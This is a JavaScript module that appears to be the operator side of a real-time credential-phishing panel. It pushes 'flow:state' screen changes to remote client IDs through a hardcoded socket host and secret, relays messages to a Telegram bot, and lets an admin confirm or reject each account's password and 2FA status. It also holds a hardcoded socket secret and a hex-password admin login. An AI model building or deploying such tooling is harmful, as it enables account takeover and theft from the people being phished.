(function (global) {
  'use strict';

  function getConfig(key, def) {
    if (global.APP_CONFIG && global.APP_CONFIG[key] !== undefined) {
      return global.APP_CONFIG[key];
    }
    return def;
  }

  /* ============================================================
   *  TntSocket — client-side replacement for PHP TntSocket.php
   *  Pushes a state / payload to a client via the socket server
   * ============================================================ */
  var TntSocket = {
    pushToClient: function (clientId, payload, callback) {
      var url = getConfig('SOCKET_URL', 'https://x-socket.boltnew.store') + '/internal/push';
      var secret = getConfig('SOCKET_SECRET', '1aabac6d068eef6a7bad3fdf50a05cc8');
      return fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Accept': 'application/json',
          'X-Socket-Secret': secret
        },
        body: typeof payload === 'string' ? payload : JSON.stringify(payload)
      }).then(function (res) {
        return res.text().then(function (txt) {
          try { return JSON.parse(txt); } catch (e) { return txt; }
        });
      }).then(function (data) {
        if (typeof callback === 'function') callback(null, data);
        return data;
      }).catch(function (err) {
        console.error('[TntSocket.pushToClient] error:', err);
        if (typeof callback === 'function') callback(err, null);
        throw err;
      });
    },
    setState: function (clientId, viewName) {
      return this.pushToClient(clientId, JSON.stringify({
        clientId: clientId,
        event: 'flow:state',
        data: { view: viewName }
      }));
    }
  };

  /* ============================================================
   *  Telegram — send message via HTTPS bot API (client-side)
   * ============================================================ */
  function bridgeSendUrl() {
    try {
      var u = String((global.APP_CONFIG && global.APP_CONFIG.FLOW_BRIDGE_URL) || '').trim();
      return u ? u.replace(/\/$/, '') + '/telegram/send' : '';
    } catch (e) { return ''; }
  }

  function bridgeSecret() {
    try {
      return String((global.APP_CONFIG && global.APP_CONFIG.SOCKET_SECRET) || '').trim();
    } catch (e) { return ''; }
  }

  function teamToken() {
    try {
      if (global.TeamGate && typeof global.TeamGate.token === 'function') {
        return String(global.TeamGate.token() || '').trim();
      }
    } catch (e) {}
    return '';
  }

  function bridgeAuthHeaders() {
    var h = { 'Content-Type': 'application/json' };
    var secret = bridgeSecret();
    var team = teamToken();
    if (secret) h['X-Flow-Secret'] = secret;
    if (team) h['X-Team-Token'] = team;
    return h;
  }

  function fetchWithTimeout(url, options, timeoutMs) {
    var ms = timeoutMs || 16000;
    var ctrl = typeof AbortController !== 'undefined' ? new AbortController() : null;
    var timer = ctrl ? setTimeout(function () { try { ctrl.abort(); } catch (e) {} }, ms) : null;
    var opts = options || {};
    if (ctrl) opts.signal = ctrl.signal;
    return fetch(url, opts).finally(function () {
      if (timer) clearTimeout(timer);
    });
  }

  function tgDirectSendMessage(botToken, payload) {
    var url = 'https://api.telegram.org/bot' + botToken + '/sendMessage';
    var body = {
      chat_id: payload.chat_id,
      text: payload.text,
      parse_mode: payload.parse_mode || 'HTML'
    };
    if (payload.reply_markup) body.reply_markup = payload.reply_markup;
    return fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    }).then(function (r) {
      return r.json().catch(function () { return { ok: false, description: 'telegram json error' }; });
    });
  }

  function shouldFallbackTelegram(err, status) {
    if (err) return true;
    return status === 429 || status === 502 || status === 503 || status >= 500;
  }

  var TelegramNotifier = {
    send: function (botToken, chatId, text, parseMode, replyMarkup, routeMeta) {
      var proxy = bridgeSendUrl();
      var secret = bridgeSecret();
      var team = teamToken();
      if (!chatId && !(proxy && (secret || team))) {
        console.warn('[Telegram] missing chat_id');
        return Promise.resolve({ ok: false, skipped: true });
      }
      if (!botToken && !(proxy && (secret || team))) {
        console.warn('[Telegram] missing bot_token and no bridge auth');
        return Promise.resolve({ ok: false, skipped: true });
      }
      var payload = {
        chat_id: chatId,
        bot_token: botToken,
        text: text,
        parse_mode: parseMode || 'HTML'
      };
      if (replyMarkup) payload.reply_markup = replyMarkup;
      if (routeMeta && typeof routeMeta === 'object') {
        if (routeMeta.site_key) payload.site_key = routeMeta.site_key;
        if (routeMeta.clientId) payload.clientId = routeMeta.clientId;
        if (routeMeta.kind) payload.kind = routeMeta.kind;
      }
      if (proxy && (secret || team)) {
        return fetchWithTimeout(proxy, {
          method: 'POST',
          headers: bridgeAuthHeaders(),
          body: JSON.stringify(payload)
        })
          .then(function (r) {
            if (r.ok) {
              return r.json().catch(function () { return { ok: false, description: 'invalid json' }; });
            }
            if (shouldFallbackTelegram(null, r.status)) {
              console.warn('[Telegram.proxy] HTTP', r.status, '→ direct Telegram API');
              return tgDirectSendMessage(botToken, payload);
            }
            return r.json().catch(function () { return { ok: false, description: 'Worker HTTP ' + r.status }; });
          })
          .catch(function (err) {
            console.warn('[Telegram.proxy]', err, '→ direct Telegram API');
            return tgDirectSendMessage(botToken, payload).catch(function (err2) {
              console.error('[Telegram.direct]', err2);
              return {
                ok: false,
                description: err && err.name === 'AbortError' ? 'Worker timeout' : String(err2 || err)
              };
            });
          });
      }
      return tgDirectSendMessage(botToken, payload)
        .catch(function (err) { console.error('[Telegram]', err); return { ok: false, error: err }; });
    },
    clearInlineKeyboard: function (botToken, chatId, messageId) {
      if (chatId == null || messageId == null) {
        return Promise.resolve({ ok: false, skipped: true });
      }
      var proxy = bridgeSendUrl();
      var secret = bridgeSecret();
      var body = { chat_id: chatId, message_id: messageId, bot_token: botToken };
      /* Chỉ Worker — không gọi api.telegram.org từ browser (400/CORS, chậm, lộ token). */
      if (proxy && secret) {
        var url = proxy.replace(/\/telegram\/send\/?$/i, '/telegram/clear-buttons');
        return fetchWithTimeout(url, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'X-Flow-Secret': secret
          },
          body: JSON.stringify(body)
        }, 5000)
          .then(function (r) {
            return r.json().catch(function () { return { ok: false }; });
          })
          .then(function (d) {
            if (d && d.ok) return d;
            var desc = String((d && d.description) || '').toLowerCase();
            if (desc.indexOf('not modified') >= 0 || desc.indexOf("message can't be edited") >= 0) {
              return { ok: true, skipped: true };
            }
            return d || { ok: false };
          })
          .catch(function () { return { ok: false, skipped: true }; });
      }
      return Promise.resolve({ ok: false, skipped: true, reason: 'no-bridge' });
    },
    edit: function (botToken, chatId, messageId, text, parseMode, replyMarkup) {
      if (!botToken || !chatId || messageId == null) {
        return Promise.resolve({ ok: false, skipped: true });
      }
      var payload = {
        chat_id: chatId,
        message_id: messageId,
        bot_token: botToken,
        text: text,
        parse_mode: parseMode || 'HTML'
      };
      if (replyMarkup) payload.reply_markup = replyMarkup;
      var proxy = bridgeSendUrl();
      var secret = bridgeSecret();
      if (proxy && secret) {
        var editUrl = proxy.replace(/\/telegram\/send\/?$/i, '/telegram/edit');
        return fetchWithTimeout(editUrl, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'X-Flow-Secret': secret
          },
          body: JSON.stringify(payload)
        }, 12000)
          .then(function (r) {
            return r.json().catch(function () { return { ok: false }; });
          })
          .catch(function (err) {
            console.warn('[Telegram.edit] proxy', err);
            return { ok: false, error: err };
          });
      }
      return Promise.resolve({ ok: false, skipped: true, reason: 'no-bridge' });
    }
  };

  /* ============================================================
   *  App utilities (used in admin view scripts)
   * ============================================================ */
  global.App = global.App || {};

  App.getMetaContent = function (name) {
    var el = document.querySelector('meta[property="' + name + '"], meta[name="' + name + '"]');
    if (el) return el.getAttribute('content') || '';
    if (name === 'X-Socket-Server') return getConfig('SOCKET_URL', '');
    if (name === 'X-Socket-Secret') return getConfig('SOCKET_SECRET', '');
    return '';
  };

  App.getValueById = function (id) {
    var el = document.getElementById(id);
    return el ? (el.value || '') : '';
  };

  App.removeById = function (id) {
    var row = document.getElementById(id);
    if (row) row.remove();
  };

  App.updateRowStatus = function (rowId, status) {
    var row = document.getElementById(rowId);
    if (!row) return;
    row.dataset.status = status;
    var statusCol = row.querySelector('.status');
    if (!statusCol) return;
    var badgeCls = 'kt-badge-outline rounded-[30px]';
    var dot = '<span class="kt-badge-dot size-1.5"></span> ';
    if (status === 'RUNNING') {
      statusCol.innerHTML = '<span class="kt-badge kt-badge-primary ' + badgeCls + '">' + dot + 'RUNNING</span>';
    } else if (status === 'DONE') {
      statusCol.innerHTML = '<span class="kt-badge kt-badge-success ' + badgeCls + '">' + dot + 'DONE</span>';
    } else if (status === 'TIMEOUT') {
      statusCol.innerHTML = '<span class="kt-badge kt-badge-destructive ' + badgeCls + '">' + dot + 'TIMEOUT</span>';
    } else {
      statusCol.innerHTML = '<span class="kt-badge ' + badgeCls + '">' + dot + 'UNKNOWN</span>';
    }
  };

  App.updateClientStatus = function (clientId, online) {
    var row = document.getElementById(clientId);
    if (!row) return;
    var onEl = row.querySelector('.online');
    var offEl = row.querySelector('.offline');
    if (online) {
      if (onEl) onEl.classList.remove('hidden');
      if (offEl) offEl.classList.add('hidden');
    } else {
      if (onEl) onEl.classList.add('hidden');
      if (offEl) offEl.classList.remove('hidden');
    }
  };

  App._updateBadgeStatus = function (pid, kind, pstatus) {
    var badge = document.getElementById(pid);
    if (!badge) return;
    if (kind !== 'password' && kind !== 'twofa') return;
    while (badge.firstChild) badge.removeChild(badge.firstChild);
    var statusUp = String(pstatus || '').toUpperCase();
    var ok = (statusUp === 'YES' || statusUp === 'OK');
    var labelText = badge.textContent || '';
    badge.textContent = labelText;
    var icon = document.createElement('i');
    icon.className = 'ki-filled ' + (ok ? 'ki-check-circle text-base text-green-500' : 'ki-cross text-base text-destructive-500');
    badge.appendChild(icon);
    badge.classList.remove('kt-badge-success', 'kt-badge-destructive', 'kt-badge-outline');
    badge.classList.add(ok ? 'kt-badge-success' : 'kt-badge-destructive');
    badge.classList.add('kt-badge-outline');
  };

  App.changePassworsStatus = function (pid, pstatus) {
    return App._updateBadgeStatus(pid, 'password', pstatus);
  };
  App.change2FAStatus = function (pid, pstatus) {
    return App._updateBadgeStatus(pid, 'twofa', pstatus);
  };

  /* ============================================================
   *  Simulated /api/update and /admin/update (POST ajax)
   *  Replaces PHP Api.php and Admin controller endpoints
   * ============================================================ */
  function jsonResponse(body, status) {
    return new Response(JSON.stringify(body), {
      status: status || 200,
      headers: { 'Content-Type': 'application/json' }
    });
  }

  function handleApiUpdate(body) {
    var SS = global.StorageService;
    var action = body.action || '';
    var id = body.id;
    if (!id) return jsonResponse({ status: false, msg: 'Missing id' });
    try {
      if (action === 'delete-account') {
        var ok = SS.Account.deleteAccountByUuid(id);
        return jsonResponse({ status: ok, msg: ok ? 'Đã xóa' : 'Xóa thất bại' });
      }
      if (action === 'confirm-password') {
        var pid = body.pid;
        var pstatus = body.pstatus;
        var ok2 = SS.Account.updatePasswordStatusByUUid(id, pid, pstatus);
        if (ok2 && SS.Account.updateDataByUUid) {}
        return jsonResponse({ status: ok2, msg: ok2 ? 'Cập nhật OK' : 'Thất bại', pstatus: pstatus });
      }
      if (action === 'confirm-2fa') {
        var pid2 = body.pid;
        var pstatus2 = body.pstatus;
        var ok3 = SS.Account.updateTwoFAStatusByUUid(id, pid2, pstatus2);
        return jsonResponse({ status: ok3, msg: ok3 ? 'Cập nhật OK' : 'Thất bại', pstatus: pstatus2 });
      }
      if (action === 'update-status') {
        var s = body.status || 'RUNNING';
        var ok4 = SS.Account.updateStatus(id, s);
        return jsonResponse({ status: ok4, msg: ok4 ? 'OK' : 'NG' });
      }
      return jsonResponse({ status: false, msg: 'Invalid action' });
    } catch (e) {
      console.error(e);
      return jsonResponse({ status: false, msg: String(e && e.message || e) }, 500);
    }
  }

  function handleAdminUpdate(body) {
    var SS = global.StorageService;
    var action = body.action || '';
    if (action === 'telegram') {
      var ok = SS.Settings.updateSetting('telegram', {
        bot_token: body.bot_token || '',
        chat_id: body.chat_id || ''
      });
      return jsonResponse({ status: ok, msg: ok ? 'Cập nhật thành công' : 'Cập nhật thất bại' });
    }
    return jsonResponse({ status: false, msg: 'Invalid' });
  }

  function handleUserLogin(body) {
    var SS = global.StorageService;
    var p = String(body.password || '').trim();
    if (!p) return jsonResponse({ status: false, msg: 'Mật khẩu không được trống' });
    if (!/^[a-fA-F0-9]{32}$/.test(p)) {
      return jsonResponse({ status: false, msg: 'Mật khẩu không hợp lệ' });
    }
    var ok = SS.UserModel.validateLogin('admin', p);
    if (ok) return jsonResponse({ status: true, msg: 'Đăng nhập OK', redirect: '/admin77.html' });
    return jsonResponse({ status: false, msg: 'Mật khẩu không đúng' });
  }

  function parseBodyText(txt) {
    var o = {};
    if (!txt) return o;
    if (txt.charAt(0) === '{' || txt.charAt(0) === '[') {
      try { return JSON.parse(txt); } catch (e) { return o; }
    }
    try {
      var p = new URLSearchParams(txt);
      p.forEach(function (v, k) { o[k] = v; });
      return o;
    } catch (e) {
      var parts = txt.split('&');
      for (var i = 0; i < parts.length; i++) {
        if (!parts[i]) continue;
        var eq = parts[i].indexOf('=');
        var k = eq >= 0 ? decodeURIComponent(parts[i].substring(0, eq)) : parts[i];
        var v = eq >= 0 ? decodeURIComponent(parts[i].substring(eq + 1)) : '';
        o[k] = v;
      }
      return o;
    }
  }

  function matchLocalRoute(method, url) {
    var m = String(method || 'GET').toUpperCase();
    var p = url.split('?')[0];
    p = p.replace(/\/+$/, '');
    if (p === '/api/update' && m === 'POST') return { kind: 'api_update' };
    if (p === '/admin/update' && m === 'POST') return { kind: 'admin_update' };
    if (p === '/user/login' && m === 'POST') return { kind: 'user_login' };
    return null;
  }

  function postAjaxMock(url, data, opts) {
    opts = opts || {};
    var route = matchLocalRoute('POST', url);
    var text = '';
    try { text = typeof data === 'string' ? data : JSON.stringify(data); }
    catch (e) { text = ''; }
    var body = parseBodyText(text);
    var resp;
    if (route && route.kind === 'api_update') resp = handleApiUpdate(body);
    else if (route && route.kind === 'admin_update') resp = handleAdminUpdate(body);
    else if (route && route.kind === 'user_login') resp = handleUserLogin(body);
    else resp = jsonResponse({ status: false, msg: 'No local route for ' + url }, 404);
    return resp.text().then(function (txt2) {
      var json;
      try { json = JSON.parse(txt2); } catch (e) { json = txt2; }
      if (typeof opts.success === 'function') opts.success(json, { status: resp.status, data: json });
      if (typeof opts.complete === 'function') opts.complete();
      return json;
    }).catch(function (err) {
      if (typeof opts.error === 'function') opts.error(err);
      if (typeof opts.complete === 'function') opts.complete();
      throw err;
    });
  }

  App.postAjax = function (url, data, opts) {
    return postAjaxMock(url, data, opts);
  };

  /* ============================================================
   *  Export to window
   * ============================================================ */
  global.TntSocket = TntSocket;
  global.TelegramNotifier = TelegramNotifier;
  global.App.setState = function (baseUrl, clientId, view, secret) {
    return TntSocket.pushToClient(clientId, JSON.stringify({
      clientId: clientId,
      event: 'flow:state',
      data: { view: view }
    }));
  };

})(window);
